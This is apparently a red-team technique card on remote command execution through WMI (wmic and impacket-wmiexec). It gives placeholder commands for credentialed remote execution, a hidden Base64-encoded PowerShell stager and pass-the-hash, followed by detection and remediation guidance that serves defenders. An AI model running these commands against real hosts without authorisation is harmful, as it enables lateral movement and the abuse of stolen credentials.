---
id: EXE-WMIC-PROC-CALL
title: "WMIC Process Call Create (Local & Remote WMI Execution)"
category: execution
attack: ["T1047"]
platforms: ["windows", "ad"]
tags: ["wmi", "lateral-movement", "lolbas", "remote-exec"]
tools: ["wmic", "impacket (wmiexec)", "netexec/crackmapexec"]
risk: medium
---
# WMIC Process Call Create (Local & Remote WMI Execution)

> **ATT&CK:** T1047 · **Category:** Execution · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

'wmic process call create' uses Windows Management Instrumentation to start a process locally or on a remote host over DCOM/RPC, making it a staple for command execution and lateral movement with valid credentials or hashes. Tools such as impacket's wmiexec wrap the same primitive to give a semi-interactive shell that writes command output to a share. Although Microsoft has deprecated the wmic.exe utility, the underlying WMI Win32_Process.Create method remains widely available and abused.

## Commands

```bash
# Local execution; spawns the command under a new process via WMI on the current host.
wmic process call create "cmd.exe /c <COMMAND>"
# Remote execution over DCOM/RPC against <TARGET> with explicit credentials.
wmic /node:<TARGET> /user:<DOMAIN>\<USER> /password:<PASS> process call create "cmd.exe /c <COMMAND>"
# Remote PowerShell stager; -enc takes a Base64-encoded, UTF-16LE command.
wmic /node:<TARGET> /user:<DOMAIN>\<USER> /password:<PASS> process call create "powershell -nop -w hidden -enc <BASE64>"
# Semi-interactive WMI shell (output retrieved from ADMIN$); no service is created on the target.
impacket-wmiexec <DOMAIN>/<USER>:<PASS>@<TARGET>
# Pass-the-hash variant that avoids a plaintext password (use 'aad3b...:<NTHASH>' when no LM hash).
impacket-wmiexec -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER>@<TARGET>
# Enumerate remote processes to confirm access and situational awareness before executing.
wmic /node:<TARGET> process list brief
```

## Detection & OPSEC

Remote WMI execution spawns the child process under WmiPrvSE.exe on the target, so Sysmon Event ID 1 / Security 4688 with parent WmiPrvSE.exe -> cmd.exe/powershell.exe is a strong signal. The Microsoft-Windows-WMI-Activity/Operational log records provider operations (Event IDs 5857/5860/5861). On the source host, wmic.exe launching with '/node:' and 'process call create' is itself high-fidelity, and the traffic is DCOM/RPC over TCP 135 followed by a dynamic high port. This is NOISY: 'process call create' is heavily signatured by EDR, and impacket-wmiexec writes output to an ADMIN$ file, leaving SMB and file artifacts.

## Remediation

wmic.exe is deprecated by Microsoft; block or remove it via WDAC or AppLocker. Restrict remote WMI/DCOM at the host firewall (limit TCP 135 and the RPC dynamic range to dedicated admin jump hosts), enforce least privilege and deploy LAPS so a single local-admin credential cannot move laterally, require MFA and tiered administration for privileged accounts, and alert on the WMI-Activity Operational log plus WmiPrvSE child-process creation.

## References

- https://attack.mitre.org/techniques/T1047/
- https://lolbas-project.github.io/lolbas/Binaries/Wmic/
- https://www.ired.team/offensive-security/lateral-movement/t1047-wmi-for-lateral-movement

